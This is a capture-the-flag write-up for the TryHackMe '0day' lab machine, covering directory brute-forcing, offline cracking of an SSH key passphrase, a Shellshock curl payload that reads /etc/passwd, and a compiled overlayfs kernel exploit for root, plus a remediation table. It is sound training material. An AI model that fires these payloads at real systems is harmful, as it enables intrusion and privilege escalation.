# TryHackMe — 0day

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Skills:** Directory brute-forcing, SSH private key cracking, Shellshock (CVE-2014-6271) exploitation, kernel exploit identification and compilation (CVE-2015-1328 / `ofs` overlayfs exploit)

> This writeup redacts flag values, keeping the method visible without handing over the room's answer directly.

## Summary

0day is an easy-rated Linux room that packs in two distinct, well-known vulnerability classes. A backup directory exposed via directory brute-forcing leaks an encrypted SSH private key, which is cracked offline — though the resulting credentials turn out to be a bit of a red herring with no direct login path. The real initial access route is **Shellshock**, exploited against a CGI script to gain code execution as `www-data`. From there, an outdated kernel is identified and exploited directly with a local privilege escalation PoC (Exploit-DB #37292, an overlayfs-based exploit) to obtain root.

## Enumeration

### Nmap

```
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13
80/tcp open  http    Apache httpd 2.4.7 (Ubuntu)
```

### Directory Enumeration (Gobuster)

```
/admin                (Status: 301)
/backup               (Status: 301)
/cgi-bin              (Status: 301)
/cgi-bin/             (Status: 403)
/secret               (Status: 301)
/uploads              (Status: 301)
```

The **`/backup`** directory and the presence of a **`cgi-bin`** directory were both immediately notable — the former as a potential source of leaked sensitive files, the latter as a classic indicator of possible Shellshock exposure.

### Backup Directory — Encrypted SSH Key

Browsing `/backup` revealed an encrypted RSA private key. It was converted for cracking with `ssh2john` and cracked offline:

```bash
ssh2john id_rsa > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

This recovered the key's passphrase:

```
letmein
```

Attempting to use the decrypted key to SSH in as a candidate user (`ryan`, a name encountered elsewhere during enumeration) was unsuccessful — the key/credential combination was out of scope for direct login, serving instead as a side artifact rather than a working path to access.

## Initial Access

### CVE-2014-6271 — Shellshock

The `cgi-bin` directory strongly suggested the web server might be invoking Bash to process CGI scripts — a configuration vulnerable to **Shellshock** if an outdated Bash version is installed. A locally discovered CGI script (`test.cgi`) was targeted directly:

```bash
curl -H "User-Agent: () { :; }; echo; echo; /bin/bash -c 'cat /etc/passwd'" "http://10.10.42.151/cgi-bin/test.cgi"
```

The malformed `User-Agent` header exploits a flaw in how vulnerable Bash versions parse function definitions passed via environment variables — anything after the closing `}` of the fake function body is executed as a shell command when Bash starts, which happens here as soon as the CGI script runs (since the web server passes HTTP headers into the CGI process's environment).

This confirmed the host was vulnerable, returning the contents of `/etc/passwd`. The same technique was used to deliver a reverse shell payload (with a `netcat` listener running on the attacker machine), returning a shell as **`www-data`**.

*(Alternatively, Metasploit includes a ready-made module for this — `exploit/multi/http/apache_mod_cgi_bash_env_exec` — which automates the same attack.)*

`user.txt` was retrieved from `/home/ryan/user.txt`.

## Privilege Escalation

**LinPEAS** was uploaded to `/tmp` and run, highlighting the kernel version as a likely escalation vector:

```
Linux ubuntu 3.13.0-32-generic
```

Searching for known kernel exploits for this version:

```bash
searchsploit linux kernel 3.13
```

Exploit-DB entry **#37292** (an overlayfs-based privilege escalation exploit, affecting the vulnerable kernel's handling of filesystem UID mapping — this family of bugs is often referenced under CVE-2015-1328) was retrieved:

```bash
searchsploit -m 37292.c
```

### Exploitation

The exploit was compiled directly on the target:

```bash
gcc 37292.c -o ofs
```

And executed:

```bash
./ofs
```

The exploit abuses a flaw in how the kernel's overlay filesystem interacted with user namespaces, allowing an unprivileged user to create a file (`/etc/ld.so.preload`) that the kernel treats as though it were created by root — and populating it with a path to a malicious shared library causes that library's code to be loaded (and executed with root privileges) by every subsequent setuid binary invocation on the system.

This returned a root shell directly:

```
whoami
root
```

`root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Sensitive backup exposed via web-accessible directory | An encrypted SSH key was left in a `/backup` directory reachable by any visitor | Never store backups, keys, or other sensitive artifacts in a web-accessible path |
| Weak SSH key passphrase | The private key's passphrase was present in common wordlists | Use strong, high-entropy passphrases for private key protection |
| CVE-2014-6271 (Shellshock) | Outdated, vulnerable Bash version invoked by CGI scripts | Patch Bash to a version with the Shellshock fix; avoid using Bash to process untrusted CGI/HTTP input where possible |
| Outdated kernel vulnerable to local privilege escalation | An old kernel version (3.13.x) susceptible to a known overlayfs privilege escalation bug | Keep the kernel patched and up to date; apply vendor security updates promptly, especially for privilege escalation-class vulnerabilities |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- `ssh2john` + John the Ripper — SSH private key passphrase cracking
- `curl` — manual Shellshock exploitation
- Metasploit (`apache_mod_cgi_bash_env_exec`) — alternative Shellshock exploitation path
- `netcat` — reverse shell listener
- LinPEAS — privilege escalation enumeration
- `searchsploit` — kernel exploit identification
- Exploit-DB #37292 (overlayfs LPE) — local privilege escalation to root
